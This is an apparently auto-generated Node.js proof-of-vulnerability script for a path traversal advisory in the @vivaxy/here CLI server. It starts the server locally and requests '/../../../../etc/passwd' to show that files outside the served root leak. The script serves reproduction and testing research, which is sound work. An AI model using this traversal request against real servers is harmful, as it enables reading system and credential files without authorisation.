// Auto-generated PoV skeleton for GHSA-m4vv-p6fq-jhqp (CWE-22)
// Package: @vivaxy/here (shape=cli — spawn binary + HTTP probe; see method.md §2.5.2 F1)
const fs = require('fs');
const path = require('path');
const http = require('http');
const { spawn } = require('child_process');

let leaked = "";
let done = false;

function finish(reason) {
    if (done) return;
    done = true;
    if (String(leaked).includes("root:")) {
        console.log("DELTATAINT_TRIGGERED");
        console.log(String(leaked).split("\n")[0]);
    } else {
        console.log("no_trigger:" + reason);
    }
    try { child && child.kill('SIGKILL'); } catch (e) {}
    process.exit(0);
}

// Locate the package's bin entrypoint. ``bin`` may be a string OR an object
// keyed by command name; pick the first executable either way.
const pkgRoot = path.dirname(require.resolve('@vivaxy/here/package.json'));
const pkgJson = JSON.parse(fs.readFileSync(path.join(pkgRoot, 'package.json'), 'utf8'));
let binPath = null;
if (typeof pkgJson.bin === 'string') {
    binPath = path.join(pkgRoot, pkgJson.bin);
} else if (pkgJson.bin && typeof pkgJson.bin === 'object') {
    const first = Object.values(pkgJson.bin)[0];
    if (typeof first === 'string') binPath = path.join(pkgRoot, first);
}
if (!binPath && pkgJson.main) {
    binPath = path.join(pkgRoot, pkgJson.main);
}
if (!binPath) { finish("no_bin_resolved"); return; }

// Spawn the CLI in a temp directory we control so it serves a known root.
// The traversal payload then has to escape that root to reach /etc/passwd.
const cwd = '/tmp';
const child = spawn(process.execPath, [binPath], {
    cwd,
    env: { ...process.env, PORT: '3000' },
    stdio: ['ignore', 'pipe', 'pipe'],
});

let stdoutBuf = "";
child.stdout.on('data', (chunk) => {
    stdoutBuf += chunk.toString();
    if (!probed && /listening|started|server.*on|\b3000\b/i.test(stdoutBuf)) {
        probed = true;
        probe();
    }
});
child.stderr.on('data', () => { /* swallow */ });
child.on('error', (err) => finish("spawn_error:" + err.code));
child.on('exit', () => { if (!done) finish("child_exited"); });

let probed = false;
function probe() {
    // Give the server one extra tick to actually bind() before connecting.
    setTimeout(() => {
        const req = http.request({
            host: '127.0.0.1', port: 3000, method: 'GET',
            path: '/../../../../etc/passwd',
        }, (res) => {
            res.on('data', (b) => { leaked += b.toString(); });
            res.on('end', () => finish("http_done"));
        });
        req.on('error', (err) => finish("http_error:" + err.code));
        req.end();
    }, 100);
}

// Hard deadline: if the server never starts listening, give up so we don't
// hit the sandbox's 10 s container timeout.
setTimeout(() => finish("startup_timeout"), 5000);
